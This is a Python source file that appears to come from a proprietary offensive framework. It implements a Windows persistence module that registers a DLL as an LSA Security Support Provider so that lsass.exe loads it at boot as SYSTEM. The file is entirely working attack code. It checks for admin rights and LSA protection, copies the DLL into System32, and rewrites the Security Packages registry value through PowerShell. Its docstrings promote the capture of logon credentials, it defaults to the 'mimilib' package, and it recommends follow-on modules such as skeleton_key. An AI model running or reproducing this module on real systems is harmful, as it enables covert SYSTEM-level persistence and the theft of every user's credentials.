"""
winxploit.modules.persistence.lsa_security_package - LSA SSP Persistence
==========================================================================

Establishes persistence by registering a DLL as a Local Security Authority
(LSA) Security Support Provider (SSP).  SSP DLLs are loaded by
``lsass.exe`` at boot and run as ``NT AUTHORITY\\SYSTEM``.

**Mechanism**: SSP DLLs are registered in the registry at:
``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\Security Packages``

This is a REG_MULTI_SZ value.  When ``lsass.exe`` starts, it calls
``LoadLibrary()`` for each registered package.  The DLL's ``SpLsaModeInitialize``
export (or ``DllMain``) is invoked, allowing the attacker to execute
arbitrary code as SYSTEM inside the LSASS process.

SSP DLLs can also intercept authentication events, enabling credential
capture (passwords, hashes) for every logon on the system.

OPSEC considerations:
    - **HIGH**: Modifying LSA Security Packages is a sensitive operation.
      EDR products and Windows Defender monitor changes to the LSA
      registry keys.  The DLL runs inside ``lsass.exe``, which is a
      protected process on modern Windows.
    - Registry modification (Sysmon Event ID 13).
    - Module load in lsass.exe (Sysmon Event ID 7).
    - LSA protection (PPL) on Windows 10+ may block loading.

Prerequisites:
    - Local Administrator access.
    - The DLL must be in ``C:\\Windows\\System32`` (lsass.exe loads from there).
    - LSA RunAsPPL must not be enabled (or the DLL must be properly signed).

MITRE ATT&CK: T1547.005 (Boot or Logon Autostart Execution: Security
               Support Provider)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_LSA_KEY = r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa"
_SEC_PACKAGES_VALUE = "Security Packages"


class LSASecurityPackagePersistence(BaseModule):
    """Establish persistence by registering an LSA Security Support Provider.

    Adds a DLL to the LSA Security Packages registry value.  The DLL is
    loaded by ``lsass.exe`` at boot as ``NT AUTHORITY\\SYSTEM`` and can
    intercept authentication events for credential capture.

    Workflow:
        1. Verify Administrator privileges.
        2. Check LSA RunAsPPL status.
        3. Copy the DLL to System32.
        4. Read the current Security Packages value.
        5. Append the new package name.
        6. Verify the modification.
        7. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/lsa_security_package"
    description = (
        "Register an LSA Security Support Provider (SSP) DLL loaded by "
        "lsass.exe at boot -- runs as SYSTEM and can capture credentials"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/005/",
        "https://docs.microsoft.com/en-us/windows/win32/secauthn/ssp-packages-provided-by-microsoft",
        "https://www.ired.team/offensive-security/credential-access-and-credential-dumping/intercepting-logon-credentials-via-custom-security-support-provider-and-authentication-package",
    ]
    mitre_attack = ["T1547.005"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Registry modification of LSA Security Packages (Sysmon Event ID 13)",
        "DLL file in C:\\Windows\\System32 (Sysmon Event ID 11)",
        "Module load in lsass.exe (Sysmon Event ID 7)",
        "Highly monitored by EDR and Windows Defender",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _package_added: bool
    _package_name: str
    _original_packages: str
    _dll_copied: bool
    _system32_dll_path: str

    def __init__(self) -> None:
        self._package_added = False
        self._package_name = ""
        self._original_packages = ""
        self._dll_copied = False
        self._system32_dll_path = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="DLL_PATH",
            description="Full path to the SSP DLL on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="PACKAGE_NAME",
            description="Name for the security package (DLL name without .dll)",
            option_type=OptionType.STRING,
            required=True,
            default="mimilib",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for LSA Security Package persistence.

        Validates:
            1. Target is Windows.
            2. Administrator privileges.
            3. LSA RunAsPPL status.
            4. Package name is not already registered.
        """
        package_name = self.get_option("PACKAGE_NAME")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="LSA Security Package persistence requires Administrator privileges"
                )

            # Check LSA RunAsPPL
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_LSA_KEY}" /v "RunAsPPL" 2>nul',
            )
            if rc == 0 and "0x1" in stdout:
                return CheckResult(
                    vulnerable=False,
                    confidence=0.9,
                    details=(
                        "LSA RunAsPPL is enabled -- custom SSP DLLs will "
                        "not be loaded unless properly signed"
                    ),
                    requirements=["Disable RunAsPPL or use a signed DLL"],
                )

            # Check current packages
            current = await self._read_packages(session)
            if package_name.lower() in current.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Package '{package_name}' already registered in "
                        f"Security Packages -- already persisted"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"LSA SSP persistence available -- Administrator "
                    f"access confirmed, RunAsPPL not enabled, "
                    f"package '{package_name}' not yet registered"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Register the LSA Security Package for persistence.

        Steps:
            1. Verify privileges and RunAsPPL status.
            2. Copy DLL to System32.
            3. Read current Security Packages.
            4. Append the new package.
            5. Write the updated value.
            6. Verify the modification.
            7. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- LSA Security Support Provider")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        dll_path = self.get_option("DLL_PATH")
        package_name = self.get_option("PACKAGE_NAME")

        # Sanitize user-provided inputs to prevent command injection
        try:
            dll_path = sanitize_command_arg(dll_path)
            package_name = sanitize_command_arg(package_name)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        self._package_name = package_name
        dll_filename = dll_path.rsplit("\\", 1)[-1]
        system32_path = f"C:\\Windows\\System32\\{dll_filename}"

        output_lines.append(f"[*] Package name   : {package_name}")
        output_lines.append(f"[*] DLL source     : {dll_path}")
        output_lines.append(f"[*] System32 path  : {system32_path}")
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="LSA SSP persistence requires Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            # RunAsPPL check
            output_lines.append("[*] Checking LSA RunAsPPL status ...")
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_LSA_KEY}" /v "RunAsPPL" 2>nul',
            )
            if rc == 0 and "0x1" in stdout:
                output_lines.append(
                    "[!] WARNING: LSA RunAsPPL is enabled -- "
                    "SSP DLL may not load unless signed"
                )
            else:
                output_lines.append("[+] LSA RunAsPPL is not enabled")
            output_lines.append("")

            # Verify source DLL
            output_lines.append("[*] Checking source DLL ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dll_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                return ModuleResult.failure(
                    error=f"SSP DLL not found at {dll_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] Source DLL confirmed: {dll_path}")
            output_lines.append("")

            # Copy DLL to System32
            output_lines.append("[*] Copying DLL to System32 ...")
            if dll_path.lower() != system32_path.lower():
                stdout, stderr, rc = await self._exec(
                    session,
                    f'copy /y "{dll_path}" "{system32_path}"',
                )
                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to copy DLL to System32: {error_detail}",
                        output="\n".join(output_lines),
                    )
                self._dll_copied = True
                self._system32_dll_path = system32_path
                output_lines.append(f"[+] DLL copied to {system32_path}")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=system32_path,
                        action=ArtifactAction.UPLOADED,
                        cleanup_command=f'del /f /q "{system32_path}"',
                        description=f"LSA SSP DLL in System32: {dll_filename}",
                    )
                )
            else:
                output_lines.append("[*] DLL already in System32")
            output_lines.append("")

            # Read current packages
            output_lines.append("[*] Reading current Security Packages ...")
            current_packages = await self._read_packages(session)
            self._original_packages = current_packages
            output_lines.append(f"[*] Current packages: {current_packages}")

            # Check if already registered
            if package_name.lower() in current_packages.lower():
                output_lines.append(
                    f"[*] Package '{package_name}' already registered"
                )
            else:
                # Add package via PowerShell (REG_MULTI_SZ)
                output_lines.append(
                    f"[*] Adding '{package_name}' to Security Packages ..."
                )
                ps_cmd = (
                    f"$current = (Get-ItemProperty "
                    f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
                    f"-Name 'Security Packages' -ErrorAction SilentlyContinue)."
                    f"'Security Packages'; "
                    f"if ($null -eq $current) {{ $current = @() }}; "
                    f"$new = [System.Collections.ArrayList]@($current); "
                    f"$new.Add('{package_name}') | Out-Null; "
                    f"Set-ItemProperty "
                    f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
                    f"-Name 'Security Packages' -Value $new.ToArray(); "
                    f"Write-Output 'PACKAGE_ADDED'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_cmd)
                if "PACKAGE_ADDED" not in stdout:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=(
                            f"Failed to add Security Package: {error_detail}"
                        ),
                        output="\n".join(output_lines),
                    )

                self._package_added = True
                output_lines.append(f"[+] Package '{package_name}' added")
            output_lines.append("")

            # Record registry artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{_LSA_KEY}\\{_SEC_PACKAGES_VALUE}",
                    action=ArtifactAction.MODIFIED,
                    description=(
                        f"LSA Security Package '{package_name}' added "
                        f"to {_SEC_PACKAGES_VALUE}"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying registration ...")
            updated = await self._read_packages(session)
            if package_name.lower() in updated.lower():
                output_lines.append(
                    f"[+] Package '{package_name}' verified in Security Packages"
                )
            else:
                output_lines.append(
                    "[!] Could not verify package registration"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Package  : {package_name}")
            output_lines.append(f"    DLL      : {system32_path}")
            output_lines.append("    Trigger  : boot (loaded by lsass.exe)")
            output_lines.append("    Context  : NT AUTHORITY\\SYSTEM (lsass.exe)")
            output_lines.append("    Note: Can intercept logon credentials")
            output_lines.append("    WARNING: Highly monitored by EDR")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"LSA SSP persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "lsa_security_package",
                "package_name": package_name,
                "dll_path": system32_path,
                "original_packages": self._original_packages,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.005"],
            next_recommended=[
                "persistence/print_monitor",
                "persistence/winlogon",
                "persistence/skeleton_key",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the LSA Security Package and DLL to undo persistence.

        Returns ``True`` if all cleanup actions succeeded.
        """
        success = True

        try:
            # Restore original packages
            if self._package_added and self._package_name:
                ps_cmd = (
                    f"$current = (Get-ItemProperty "
                    f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
                    f"-Name 'Security Packages').'Security Packages'; "
                    f"$new = $current | Where-Object {{ $_ -ne '{self._package_name}' }}; "
                    f"Set-ItemProperty "
                    f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
                    f"-Name 'Security Packages' -Value $new; "
                    f"Write-Output 'PACKAGE_REMOVED'"
                )
                stdout, _, rc = await self._run_ps(session, ps_cmd)
                if "PACKAGE_REMOVED" in stdout:
                    self._package_added = False
                else:
                    success = False

            # Delete DLL from System32
            if self._dll_copied and self._system32_dll_path:
                _, _, rc = await self._exec(
                    session,
                    f'del /f /q "{self._system32_dll_path}"',
                )
                if rc == 0:
                    self._dll_copied = False
                else:
                    success = False

            return success
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()

    async def _read_packages(self, session: Any) -> str:
        """Read the current LSA Security Packages value."""
        ps_cmd = (
            "(Get-ItemProperty "
            "-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
            "-Name 'Security Packages' -ErrorAction SilentlyContinue)."
            "'Security Packages' -join ','"
        )
        stdout, _, rc = await self._run_ps(session, ps_cmd)
        return stdout.strip() if rc == 0 else ""
